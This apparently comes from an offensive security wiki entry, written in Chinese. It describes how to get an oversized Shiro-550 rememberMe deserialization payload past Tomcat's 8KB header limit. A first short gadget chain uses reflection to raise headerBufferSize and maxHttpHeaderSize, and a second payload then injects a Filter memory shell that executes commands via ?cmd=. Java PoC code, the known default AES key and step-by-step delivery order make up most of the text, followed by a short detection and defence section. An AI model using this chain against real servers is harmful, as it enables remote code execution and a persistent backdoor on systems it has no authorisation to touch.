---
id: web-java-framework-shiro-rememberme-header-size-reflect-raise-limit-memshell
title: Shiro rememberMe 载荷超过 8KB 请求头上限被拒时：反射定位 Tomcat Connector→ConnectionHandler.global→RequestInfo.req→Http11InputBuffer.headerBufferSize 改写为 10000 并 setMaxHttpHeaderSize，抬升头限制后重投内存马
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-rememberme-tomcat-header-size-reflect-raise
aliases:
- Shiro 请求头过大绕过
- maxHttpHeaderSize 反射修改
- headerBufferSize 反射
- rememberMe 超长 Cookie
- Tomcat 8KB 头限制绕过
tags:
- java
- shiro
- tomcat
- memshell
- reflection
- deserialization
- header-size
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V721
  verified_at: '2026-11-14T03:18:20+08:00'
  notes: 已对照 content.md 与 img01-13 核对：Http11Processor 构造用 protocol.getMaxHttpHeaderSize() 建 Http11InputBuffer（图03），图10 为大 rememberMe 返回 400 Request header is too large 及 Http11InputBuffer.fill 栈；反射链与原文代码逐级一致：WebappClassLoaderBase.getResources().getContext()→StandardContext.context(ApplicationContext)→ApplicationContext.service(StandardService)→findConnectors→scheme.length()==4→AbstractHttp11Protocol→AbstractProtocol.getDeclaredClasses() 类名长度 52/60 识别 ConnectionHandler→global(RequestGroupInfo)→processors→RequestInfo.req→req.getInputBuffer().headerBufferSize=10000→setMaxHttpHeaderSize(10000)；投递顺序图11-13（先短链改上限、再重投超长载荷、cmd=calc 弹计算器）与正文一致。已修正：1)『同一会话重投』改为进程级重投（headerBufferSize/setMaxHttpHeaderSize 改动不依赖会话）；2) PoC 投递顺序 ?cmd=id 改为 ?cmd=calc（图13 实际为 calc）；3) 检测阈值『接近 8KB』改为『超过默认 8KB』；4) 触发条件反射限制措辞。affected_versions 未设正确：原文只给测试环境 tomcat-embed-core-9.0.45，非受影响版本声明。4 个 wikilink 目标均存在；dedup 为 new（0 duplicate/0 likely_duplicate）。severity medium/confidence high 与『需 Shiro-550 入口+gadget、图10-13 有前后对比』相符。未验证点：未搭建该
    Tomcat/Shiro 环境复跑。
---

# 一句话结论

Shiro-550 的 rememberMe Cookie 承载整条序列化链时，若载荷让请求头超过 Tomcat 默认 8KB 上限会被 400 拒绝；可以先投递一条"修改头上限"的短链——从当前线程的 `WebappClassLoaderBase` 反射走 `StandardContext.context`（ApplicationContext）→ `service`（StandardService）→ `findConnectors()` → `AbstractProtocol.getHandler()` 拿 `ConnectionHandler.global`（RequestGroupInfo）→ `processors` 列表中每个 `RequestInfo.req` 的 `Http11InputBuffer`，把 `headerBufferSize` 改为 10000 并调用 `setMaxHttpHeaderSize(10000)`——之后重投原有超长载荷即可正常进入反序列化，完成 Filter 内存马注入。

# 原理

- **8KB 上限来自协议层而非应用**：`AbstractHttp11Protocol.maxHttpHeaderSize` 默认 8192，实际缓冲在 `Http11InputBuffer` 的 `headerBufferSize`；请求行+头部超出即抛 "Request header is too large"，在进入 Shiro 过滤器与反序列化之前就被拒绝（原文图 10 的 400 页面）。
- **上限是可反射改写的普通字段**：`Http11InputBuffer.headerBufferSize` 是实例字段，`AbstractHttp11Protocol.setMaxHttpHeaderSize(int)` 是公开方法；拿到活跃的 `Http11Processor` 对应对象即可改。难点只在"从 Web 层反查协议层"。
- **反查路径**：`Thread.currentThread().getContextClassLoader()`（`WebappClassLoaderBase`）→ `getResources().getContext()` 得 `StandardContext` → 反射 `StandardContext.context` 字段得 `ApplicationContext` → 反射 `ApplicationContext.service` 字段得 `StandardService` → `findConnectors()`；对 scheme 长度为 4（http）的 Connector 取 `getProtocolHandler()`，若是 `AbstractHttp11Protocol`：
  - 枚举 `AbstractProtocol.getDeclaredClasses()`，用类名长度 52/60 识别 `AbstractProtocol$ConnectionHandler`（跨版本类名差异），取 `global` 字段（`RequestGroupInfo`）；
  - 取 `RequestGroupInfo.processors` 列表，对每个 `RequestInfo` 反射 `req` 字段得 `org.apache.coyote.Request`，对其 `getInputBuffer()` 设 `headerBufferSize=10000`；
  - 再对协议对象 `setMaxHttpHeaderSize(10000)`，新分配的 Processor 也带上放宽后的上限。
- **为什么需要先"投一条短链"**：超长载荷本身无法通过 8KB 检查，但这条修改头上限的链很短（TemplatesImpl 类字节码序列化后仍可在 8KB 内），经 CC11 + Shiro 默认密钥进入反序列化执行静态块后，头限制已被放宽；随后重发原超长 rememberMe 即可。
- **与"两段式 body 加载"的区别**：两段式方案是把大字节码放进 POST body、由自定义 ClassLoader 读取（不碰头限制）；本方案直接把上限抬高，让原始 Cookie 载荷完整通过，随后仍走常规 Filter 内存马注入链。

# 触发条件

- Shiro 存在默认/已知 AES 密钥（Shiro-550 类入口），且 classpath 有可用的 TemplatesImpl 链（CC11 等）。
- 目标为 Tomcat 且反射未被 SecurityManager/模块强封装阻断，`AbstractHttp11Protocol` 为 HTTP Connector 实现。
- 载荷大小恰好受 8KB 请求头上限约束（大字节码、多 gadget 时常见）。

# 利用步骤

1. 先用常规 CC11+TemplatesImpl 生成"改头上限"类（静态块走上述反射链，`headerBufferSize=10000`、`setMaxHttpHeaderSize(10000)`），序列化后 AES 加密放入 rememberMe 发送——该请求本身能通过 8KB 检查。
2. 确认服务端已执行（无回显时可经第二步行为验证）：重新发送原本超长、之前被 400 拒绝的载荷（如需注入的 Filter 内存马 TomcatInject.ser）。
3. 超长载荷通过头检查后进入 Shiro 反序列化，TemplatesImpl 静态块注入 Filter 内存马；请求带 `?cmd=` 即执行命令（原文图 12/13）。

# PoC

```java
// 改头上限类（TemplatesImpl 静态块），原文关键反射链
Field contextField = StandardContext.class.getDeclaredField("context");
Field serviceField = ApplicationContext.class.getDeclaredField("service");
Field requestField = RequestInfo.class.getDeclaredField("req");
Field headerSizeField = Http11InputBuffer.class.getDeclaredField("headerBufferSize");
Method getHandlerMethod = AbstractProtocol.class.getDeclaredMethod("getHandler", (Class<?>[]) null);
// 逐级：WebappClassLoaderBase→StandardContext.context→ApplicationContext.service→StandardService
StandardService svc = (StandardService) serviceField.get(
    contextField.get(webappClassLoaderBase.getResources().getContext()));
for (Connector c : svc.findConnectors()) {
    if (c.getScheme().length() == 4) {                       // http
        ProtocolHandler ph = c.getProtocolHandler();
        if (ph instanceof AbstractHttp11Protocol) {
            for (Class<?> cl : AbstractProtocol.class.getDeclaredClasses()) {
                if (cl.getName().length() == 52 || cl.getName().length() == 60) { // ConnectionHandler（跨版本）
                    Field globalField = cl.getDeclaredField("global");
                    Field processorsField = RequestGroupInfo.class.getDeclaredField("processors");
                    RequestGroupInfo global = (RequestGroupInfo) globalField.get(getHandlerMethod.invoke(ph, (Object[]) null));
                    for (Object ri : (List<?>) processorsField.get(global)) {
                        Request req = (Request) requestField.get(ri);
                        headerSizeField.set(req.getInputBuffer(), 10000);
                    }
                }
            }
            ((AbstractHttp11Protocol) ph).setMaxHttpHeaderSize(10000);
        }
    }
}
```

```text
# 投递顺序（rememberMe = AES(序列化字节)，密钥 kPH+bIxk5D2deZiIxcaaaA==）
1) 短载荷：CC11+TemplatesImpl(改头上限类) → 服务端执行后 8KB 上限变为 10000（原文图 11）
2) 长载荷：CC11+TemplatesImpl(Filter 内存马类) → 通过头检查并注入（图 12）
3) 访问 ?cmd=calc → 命令回显（图 13，原文弹出计算器）
```

# 变体与关联

- 变体：不抬头上限，把大字节码放 POST body 交给自定义 ClassLoader 读取——见 [[web-java-framework-shiro-rememberme-two-stage-memshell-loader]]（同样以短 rememberMe 为入口，机制不同）。
- 关联：[[web-java-framework-shiro-rememberme-spring-interceptor-memshell-classdata]]（Spring 拦截器内存马）；[[web-java-component-tomcat8-echo-chain-requestgroupinfo-getnote-writer]]（同一 `RequestInfo.req→getNote(1)` 反查回显思路）；[[web-java-framework-shiro-550-hardcoded-key-deserialization]]（Shiro-550 入口与密钥）。
- 边界：`headerBufferSize` 是实例字段，只影响当前活跃 Processor；`setMaxHttpHeaderSize` 对新 Processor 生效，两步都要做。Tomcat 7 无此路径（原文注明其内存马注入本身在 Tomcat 7 不可用）。

# 检测与防御

- 检测：rememberMe Cookie 异常大（超过默认 8KB）；同一来源先出现一条短 rememberMe 请求随后立即跟随超长 rememberMe；运行期 `AbstractHttp11Protocol.maxHttpHeaderSize` 与默认 8192 不一致；反序列化告警与 Filter 链异常。
- 防御：更换强随机密钥并升级 Shiro；`ObjectInputFilter` 白名单；关闭不必要的 rememberMe；对 com.sun.org.apache.xalan/TemplatesImpl 反序列化拦截；限制单客户端请求头大小变更（WAF 前置直接拒绝超长 Cookie）。
- 说明：本文为内存马投递的"头限制绕过"环节，完整利用仍需 Shiro-550 入口与可用 gadget；severity 记为 medium，confidence high（原文图 10-13 有前后对比与命令回显）。
